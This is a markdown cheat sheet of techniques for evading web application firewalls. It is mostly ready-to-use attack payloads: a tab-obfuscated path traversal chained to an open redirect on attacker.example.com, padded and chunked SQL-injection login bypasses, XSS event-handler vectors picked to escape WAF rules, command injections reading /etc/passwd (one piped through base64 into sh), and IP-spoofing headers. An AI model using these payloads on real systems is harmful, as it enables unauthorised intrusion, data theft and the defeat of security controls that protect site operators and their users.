# WAF Evasion Techniques — Complete Reference

## Priority Payload: Tab-Dot-Backslash Traversal (Try This First)

**Payload**: `%2f%2e%09%2e%5c`

**Decoded**: `/.<TAB>.\`

- `%2f` = `/`, `%2e` = `.`, `%09` = horizontal tab, `%5c` = `\`

**Why it works**: WAF signatures look for `../` or `%2e%2e%2f` (adjacent dots). Tab between two dots → never adjacent → WAF sees `.<TAB>.` and misses it. Path-normalising parsers (IIS, Nginx/Windows, some Java containers) strip intra-segment whitespace + treat `\` as separator → real traversal.

**Applicability**: CSPT (highest value — try first), path traversal, LFI, SSRF via redirect.

```
# Single traversal
GET /viewpost/%2f%2e%09%2e%5c HTTP/1.1

# Three levels up
GET /viewpost/%2f%2e%09%2e%5c%2f%2e%09%2e%5c%2f%2e%09%2e%5c HTTP/1.1

# CSPT + open-redirect chain
GET /viewpost/%2f%2e%09%2e%5c%2f%2e%09%2e%5c%2fredirect%3fu=https:%2f%2fattacker.example.com HTTP/1.1
```

---

## Tier 1: Body Padding (Payload Size Overflow)

WAFs inspect request bodies up to a limit. Front-load garbage to push real payload past inspection window.

| WAF | Default Limit | Notes |
|-----|--------------|-------|
| AWS WAF | 8KB | Configurable to 64KB per rule group |
| Cloudflare | 128KB (free) | Plan-dependent |
| Akamai | 8–64KB | Kona Site Defender varies |
| ModSecurity | 128KB | `SecRequestBodyInMemoryLimit` |
| Imperva | 64–128KB | Cloud WAF vs SecureSphere differ |
| F5 BIG-IP ASM | 16–64KB | `max_json_body_size` |
| Azure WAF | 128KB | App Gateway v2 default |
| Barracuda | 64KB | WAF-as-a-Service may differ |

**JSON:**
```json
{"padding":"AAAAAA...256KB...AAAAAA","username":"admin","password":"' OR 1=1--"}
```

**URL-encoded:**
```
padding=AAAAAA...256KB...AAAAAA&username=admin&password=%27+OR+1%3D1--
```

**Escalation:**

| Attempt | Size |
|---------|------|
| 1 | 256KB |
| 2 | 512KB |
| 3 | 1MB |
| 4 | 2MB (final) |

If server returns 413: binary search between WAF limit and server max body size.

---

## Tier 2: Encoding Variations

```
# Double URL encode (bypasses many WAFs)
'  →  %2527    "  →  %2522    <  →  %253C    /  →  %252F

# Triple encode
'  →  %252527

# Fullwidth chars (U+FF00 block)
'  →  ＇(U+FF07)   <  →  ＜(U+FF1C)   >  →  ＞(U+FF1E)

# HTML entities (XSS)
<  →  &#60  or  &#x3C  or  &#0060  (without semicolons work in many browsers)

# MySQL hex literals
SELECT 0x61646D696E  -- = 'admin'

# PostgreSQL escape
SELECT E'\x61\x64\x6D\x69\x6E'

# MSSQL CHAR()
SELECT CHAR(97)+CHAR(100)+CHAR(109)+CHAR(105)+CHAR(110)  -- 'admin'
```

---

## Tier 3: Case & Comment Manipulation

**SQL:**
```
# Case randomization
SeLeCt * FrOm users WhErE id=1

# Inline comments
UN/**/ION SE/**/LECT 1,2,3

# Versioned comments (MySQL)
/*!50000SELECT*/ @@version

# Whitespace alternatives
SELECT%09*%09FROM  (tab)    SELECT%0A*%0AFROM  (newline)
```

**XSS event handlers not in WAF rulesets:**
```
ontoggle        <details open ontoggle=alert(1)>
onpointerover   <div onpointerover=alert(1)>x</div>
onanimationend  <style>@keyframes x{}</style><div style="animation:x" onanimationend=alert(1)>
onfocusin       <input onfocusin=alert(1) autofocus>
onscrollend     <div style="overflow:auto;height:1px" onscrollend=alert(1)><br><br></div>
```

**Command injection:**
```
# Wildcards
cat /et?/pa??wd

# Variable expansion
c$()at /etc/passwd    {cat,/etc/passwd}

# $IFS as space
cat${IFS}/etc/passwd

# Base64
echo Y2F0IC9ldGMvcGFzc3dk | base64 -d | sh

# Alternative read commands
tac, nl, sort, xxd, base64 (all read /etc/passwd)
```

---

## Tier 4: Content-Type Manipulation

```
Content-Type: application/x-www-form-urlencoded    (if WAF expects JSON)
Content-Type: multipart/form-data; boundary=----x
Content-Type: text/plain

# Charset tricks
Content-Type: application/x-www-form-urlencoded; charset=ibm037
Content-Type: application/json; charset=utf-16le
Content-Type: application/x-www-form-urlencoded; charset=invalid  (may skip inspection)
```

---

## Tier 5: HTTP Method Override

```
X-HTTP-Method-Override: PUT
X-Original-URL: /admin
POST /endpoint?_method=DELETE
_method=PUT in body
```

---

## Tier 6: Chunked Transfer Encoding

```http
POST /endpoint HTTP/1.1
Transfer-Encoding: chunked

4
user
8
name=adm
d
in&password='
6
 OR 1=
3
1--
0

```

Variations: `Transfer-Encoding: chunked, identity`, `Transfer-Encoding : chunked` (space before colon), `Transfer-encoding: chunked` (lowercase), `Transfer-Encoding: CHUNKED`.

---

## Tier 7: HTTP Parameter Pollution (HPP)

```
username=admin&username=admin' OR 1=1--
```

| Framework | Duplicate Param Behavior |
|-----------|-------------------------|
| PHP/Apache | Uses LAST |
| ASP.NET/IIS | Concatenates all with comma |
| JSP/Tomcat | Uses FIRST |
| Django/Rails/Node Express | Uses LAST |
| Flask/Go | Uses FIRST |

Strategy: WAF checks first → put benign first + payload last (works against PHP/Django/Rails).

---

## Tier 8: Header-Based IP/UA Spoofing

```
X-Forwarded-For: 127.0.0.1
X-Real-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Forwarded: for=127.0.0.1

# Internal/trusted IPs
X-Forwarded-For: 10.0.0.1
```

---

## Tier 9: Protocol-Level Evasion

```
# HTTP/2
ccurl h2check GET <url>

# H2C smuggling
Connection: Upgrade, HTTP2-Settings
Upgrade: h2c

# Path tricks
GET /./endpoint          GET //endpoint          GET /endpoint/.
GET /endpoint%00.html    GET /%65%6E%64%70...    GET /endpoint%09

# Rate limit evasion
GET /Login     GET /./login     GET /login?_=<timestamp>
X-Forwarded-For: 10.0.0.$((RANDOM % 255))
```
